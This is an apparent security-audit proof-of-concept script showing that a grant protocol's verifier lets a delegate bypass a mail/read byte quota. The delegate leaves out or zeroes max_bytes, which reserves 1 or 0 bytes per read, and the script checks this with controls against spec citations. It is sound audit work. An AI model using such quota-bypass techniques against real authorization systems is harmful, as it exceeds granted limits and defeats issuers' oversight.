#!/usr/bin/env python3
"""
PoC QUOTA-02 (MEDIUM) - `seallink/bytes` quota on `mail/read` is bypassed by simply omitting (or
zeroing) the optional `max_bytes` argument: the reservation is `1` (or `0`) byte for a message whose
actual size the verifier already knows, and the issuer cannot force the argument because the
`where.max_bytes` predicate is never evaluated against `payload.arguments`.

Normative text
  * SPEC-01 §6.2 (`SL-WIRE-016`): "a missing constrained argument ALWAYS fails with
    `INVOKE_CONSTRAINT_FAILED`".
  * SPEC-06 §2.1 (`SL-GRNT-006`): the executor MUST "evaluate every `where` predicate (`SL-WIRE-016`)
    against `payload.arguments` (`INVOKE_CONSTRAINT_FAILED`)"; §4 Step 11e: "profile-specific
    server-side checks (`mail/read` `actual_message_meta` ...) **and** 7-predicate `where` evaluation
    against `invocation.arguments`".
  * SPEC-06 §2.2 item 1 (`SL-GRNT-007`): Phase 1 "computes the profile-defined **maximum** debit for
    every quota key consumed by the action"; `registry/constraints.json` settlement rule:
    "0 <= actual <= reserve; actual > reserve refuses QUOTA_EXCEEDED"; SPEC-07 §4.2: reservation
    rounding is "always upward/conservative".

Verifier / registry
  * `_match_capability_where` (tools/seallink_verifier.py l.9242-9256): for `mail/read`, the keys
    `sender_domain` and `max_bytes` are matched ONLY against `actual_message_meta` and then
    `continue` - `arguments` is neither required to contain the key nor compared with the predicate.
  * `compute_quota_debit` (l.647-649) == `registry/constraints.json` `reserve_formula`:
    `arguments['size_bytes'] or arguments['max_output_bytes'] or arguments['max_bytes'] or '1'`
    -> an absent bound reserves ONE byte; a declared "0" reserves ZERO bytes, although
    `actual_message_meta.size_bytes` (verifier-local, already consulted for the predicate) is 1024.
  * `commit_result` Pass 1 then refuses the honest settlement (`settled = 1024 > reserved = 1`)
    with `QUOTA_EXCEEDED`, so real usage can never be accounted either.

Attacker: the grant recipient (malicious delegate/agent) - controls only the signed invocation.

Run from the repo root:
    .temp/venv/bin/python audit-artifacts/spec3-auth/poc_quota_02_mail_read_bytes_quota_bypass.py
Exit status: 0 iff the vulnerability reproduces.
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

sys.dont_write_bytecode = True
ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402
import build_refusal_matrix as brm  # noqa: E402  (imported as a module only; nothing is rebuilt)

GEN = brm.GENESIS_MAIN
TARGET = "mailbox:id/alice:work"
MSG_SIZE = 1024       # actual stored message size reported by the provider's own store
QUOTA_MAX = 2048      # issuer: "at most 2048 bytes of mail over the whole grant term"
QKEY = f"seallink/bytes|{TARGET}|bytes|term"


def fixture() -> dict[str, Any]:
    """Stock ADMIT fixture (`mail/read`, concrete executor) + per-message cap + cumulative bytes quota."""
    f = brm._base_invocation_fixture()
    gp = copy.deepcopy(f["bundle"]["grants"][0]["payload"])
    gp["capabilities"][0]["where"] = {"folder": {"in": ["Invoices"]}, "max_bytes": {"range": ["1", str(MSG_SIZE)]}}
    gp["capabilities"][0]["quotas"] = [
        {"kind": "seallink/bytes", "max": str(QUOTA_MAX), "resource": TARGET, "unit": "bytes", "window": "term"}
    ]
    brm._reanchor_grant(f, gp)
    return f


def new_verifier() -> sv.Tier1Verifier:
    return sv.Tier1Verifier(  # exact vectors/RUNNERS.md §2 defaults
        pinned_network="main", pinned_genesis=GEN, operator_min_depth=1, allow_window_only=False,
        enforce_schemas=True, require_jsonschema=True,
    )


def read_n(extra_args: dict[str, Any], n: int, size: int = MSG_SIZE) -> tuple[list[tuple[str, str | None]], dict[str, Any]]:
    """n `mail/read` invocations (distinct message_id + nonce) on ONE journal; returns (verdict, reserved)."""
    f = fixture()
    v = new_verifier()
    journal = sv.FencedJournal.from_dict(f["journal"])
    meta = {"folder": "Invoices", "size_bytes": str(size)}  # provider-observed (verifier-local) metadata
    out: list[tuple[str, str | None]] = []
    last: dict[str, Any] = {}
    for i in range(n):
        ip = copy.deepcopy(f["invocation"]["payload"])
        ip["nonce"] = brm._h32(f"poc-quota-02-{i}")
        ip["arguments"] = {"folder": "Invoices", "message_id": f"msg-{i}", **extra_args}
        inv = sl.sign_envelope(ip, [f["_keys"]["agent_req"]["sk"]])
        res = v.admit_and_reserve(inv, f["bundle"], sv.ChainView(f["chain"]), journal, f["executor_cfg"], actual_message_meta=meta)
        if res.verdict == "ADMIT":
            out.append(("ADMIT", journal.entries[-1]["body"]["reservations"][0]["amount"]))
            last = {"f": f, "v": v, "journal": journal, "inv": inv, "details": res.details}
        else:
            out.append((str(res.refusal_code), None))
    return out, last


def honest_settlement(ctx: dict[str, Any]) -> str:
    """The provider tries to settle what it really disclosed (1024 bytes) for the last admitted read."""
    f, v, journal, inv = ctx["f"], ctx["v"], ctx["journal"], ctx["inv"]
    rp = {
        "action": "mail/read",
        "executor_name": f["executor_cfg"]["name"],
        "genesis": GEN,
        "grant_id": inv["payload"]["proof_path"][0]["grant_id"],
        "invocation_id": sl.object_id(inv["payload"]),
        "network": "main",
        "outcome": "executed",
        "recorded_at": f["chain"]["now"],
        "result_sha256": brm._h32("poc-quota-02-result"),
        "settlements": [{
            "account": "own", "kind": "seallink/bytes", "released": "0", "reserved": str(MSG_SIZE),
            "resource": TARGET, "settled": str(MSG_SIZE), "unit": "bytes", "window": "term",
        }],
        "tip_hash": f["chain"]["tip_hash"],
        "tip_height": f["chain"]["tip_height"],
        "type": "seallink-receipt/1",
    }
    rcpt = sl.sign_envelope(rp, [f["_keys"]["host_rcpt"]["sk"]])
    res = v.commit_result(
        rcpt, journal, f["executor_cfg"], invocation_id=rp["invocation_id"], grant_id=rp["grant_id"],
        actual_quota_usage={QKEY: MSG_SIZE},
    )
    return res.verdict if res.verdict != "REFUSE" else str(res.refusal_code)


def session_duration_variant() -> list[tuple[str, list[tuple[str, str | None]]]]:
    """Informational (same root cause, registry-conformant): `seallink/duration` on `agent/session`.
    `max_wall_sec` is optional in AgentSessionArgs; registry formula falls back to '1'."""
    slot = "station:id/station-a:slot1"
    rows: list[tuple[str, list[tuple[str, str | None]]]] = []
    for label, extra in (("max_wall_sec=3600", {"max_wall_sec": "3600"}), ("max_wall_sec omitted", {})):
        f = brm._contract_fx()
        gp = copy.deepcopy(f["bundle"]["grants"][0]["payload"])
        gp["capabilities"][0]["quotas"] = [
            {"kind": "seallink/count", "max": "5", "resource": slot, "unit": "starts", "window": "term"},
            {"kind": "seallink/duration", "max": "3600", "resource": slot, "unit": "seconds", "window": "term"},
        ]
        brm._reanchor_grant(f, gp)
        v = new_verifier()
        journal = sv.FencedJournal.from_dict(f["journal"])
        out: list[tuple[str, str | None]] = []
        for i in range(4):
            ip = copy.deepcopy(f["invocation"]["payload"])
            ip["nonce"] = brm._h32(f"poc-quota-02-dur-{i}")
            ip["arguments"] = {"config_sha256": brm._h32("cfg-agreed"), "op": "start", "session_slot": "slot1", **extra}
            inv = sl.sign_envelope(ip, [f["_keys"]["agent_req"]["sk"]])
            res = v.admit_and_reserve(inv, f["bundle"], sv.ChainView(f["chain"]), journal, f["executor_cfg"])
            if res.verdict == "ADMIT":
                sec = next(ln["amount"] for ln in journal.entries[-1]["body"]["reservations"] if ln["unit"] == "seconds")
                out.append(("ADMIT", sec))
            else:
                out.append((str(res.refusal_code), None))
        rows.append((label, out))
    return rows


def main() -> int:
    ok = True
    n = 8  # 8 x 1024 = 8192 bytes disclosed against a 2048-byte quota

    print(f"grant: mail/read where max_bytes in [1,{MSG_SIZE}], quota seallink/bytes max {QUOTA_MAX} (term); "
          f"every stored message is {MSG_SIZE} bytes")

    print("== positive control: caller declares arguments.max_bytes = 1024")
    ctl, _ = read_n({"max_bytes": str(MSG_SIZE)}, 4)
    print("   ->", ctl)
    ok &= ctl == [("ADMIT", "1024"), ("ADMIT", "1024"), ("QUOTA_EXCEEDED", None), ("QUOTA_EXCEEDED", None)]

    print("== negative control: where.max_bytes IS enforced server-side (actual size 1025 > range)")
    neg, _ = read_n({}, 1, size=MSG_SIZE + 1)
    print("   ->", neg)
    ok &= neg == [("INVOKE_CONSTRAINT_FAILED", None)]

    print("== ATTACK A: caller omits the constrained argument `max_bytes`")
    att_a, ctx = read_n({}, n)
    print("   ->", att_a)
    a_ok = att_a == [("ADMIT", "1")] * n
    ok &= a_ok
    used = sum(ctx["journal"].quotas_used.values()) if ctx else None
    print(f"   journal balance after {n} reads of {MSG_SIZE} B each ({n * MSG_SIZE} B disclosed): used = {used} / {QUOTA_MAX}")

    print("== ATTACK B: caller declares arguments.max_bytes = \"0\" (outside the signed range [1,1024]; the predicate is never applied to the argument)")
    att_b, _ = read_n({"max_bytes": "0"}, n)
    print("   ->", att_b)
    b_ok = att_b == [("ADMIT", "0")] * n
    ok &= b_ok

    print("== Phase 2: provider tries to settle the real usage of the last ATTACK-A read (1024 B)")
    st = honest_settlement(ctx) if ctx else "n/a"
    print("   commit_result ->", st, "(reserved 1 < actual 1024: the real debit can never be journaled)")
    ok &= st == "QUOTA_EXCEEDED"

    print("== informational, same root cause: agent/session `start` x4 with quota seallink/duration max 3600 s (term)")
    for label, out in session_duration_variant():
        print(f"   {label:<22} ->", out)

    print()
    print(f"observed     : {n}/{n} reads ADMITTED, reservations of 1 byte (A) / 0 bytes (B) each; "
          f"{n * MSG_SIZE} bytes readable against a {QUOTA_MAX}-byte quota")
    print("spec-expected: REFUSE INVOKE_CONSTRAINT_FAILED (missing constrained argument, SPEC-01 §6.2) - or, at the")
    print(f"               latest, QUOTA_EXCEEDED on the 3rd read (maximum debit {MSG_SIZE} B each, SPEC-06 §2.2).")
    print("RESULT:", "VULNERABLE (reproduced)" if ok else "not reproduced")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
